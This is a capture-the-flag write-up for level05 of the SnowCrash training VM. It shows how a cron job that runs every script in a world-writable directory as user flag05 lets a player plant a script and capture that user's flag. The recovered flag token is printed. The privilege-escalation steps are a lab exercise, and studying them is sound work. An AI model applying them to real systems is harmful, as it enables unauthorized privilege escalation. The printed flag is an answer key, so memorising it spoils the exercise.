# Abstract

```shell
level05@SnowCrash:/$ find / -user flag05 -print 2>/dev/null
/usr/sbin/openarenaserver
/rofs/usr/sbin/openarenaserver
```

# Steps

```shell
#!/bin/sh

for i in /opt/openarenaserver/* ; do
        (ulimit -t 5; bash -x "$i")
        rm -f "$i"
done
```

Check content and permissions on `/opt/openarenaserver/*` with `ls -lah`
```shell
drwxrwxr-x+ 2 root root  40 Dec  1 02:31 openarenaserver
```

upon login we are greeted by message: You have new mail.
checking /var/mail shows file level05, which contains a cronjob which executes 
```shell
/usr/sbin/openarenaserver
*/2 * * * * su -c "sh /usr/sbin/openarenaserver" - flag05
```

This means, that there is a job, that runs every second minute (https://crontab.guru/every-2-minutes) and runs (-c) the script we previously discovered as user *flag05*. [[xxxxx]](https://man7.org/linux/man-pages/man1/su.1.html), [[yyyyy]](https://linoxide.com/understand-linux-su-command-function-with-example/)

With that we can now create a bash script that executes 'getflag' as *flag05* in `/opt/openarenaserver`, i.e.

```shell
getflag > /tmp/flag.txt
```

After the cron job executed, we can have a look at the content of the created file:

`cat /tmp/flag.txt`

`viuaaale9huek52boumoomioc`



# Resources

https://www.cherryservers.com/blog/how-to-use-cron-to-automate-linux-jobs-on-ubuntu-20-04

https://superuser.com/questions/306163/what-is-the-you-have-new-mail-message-in-linux-unix

Script Analysis:

https://man7.org/linux/man-pages/man3/ulimit.3.html

https://man7.org/linux/man-pages/man1/bash.1.html

https://explainshell.com/explain/1/su

https://man7.org/linux/man-pages/man1/su.1.html

https://linoxide.com/understand-linux-su-command-function-with-example/

https://www.folkstalk.com/2022/09/difference-between-su-and-su-with-code-examples.html

Cron:

https://serverfault.com/questions/78159/what-could-cause-permission-denied-for-command-crontab-e

File Permissions:

https://unix.stackexchange.com/questions/228925/how-do-you-set-the-t-bit

https://docs.oracle.com/cd/E19120-01/open.solaris/819-3321/secfile-69/index.html


# Appendix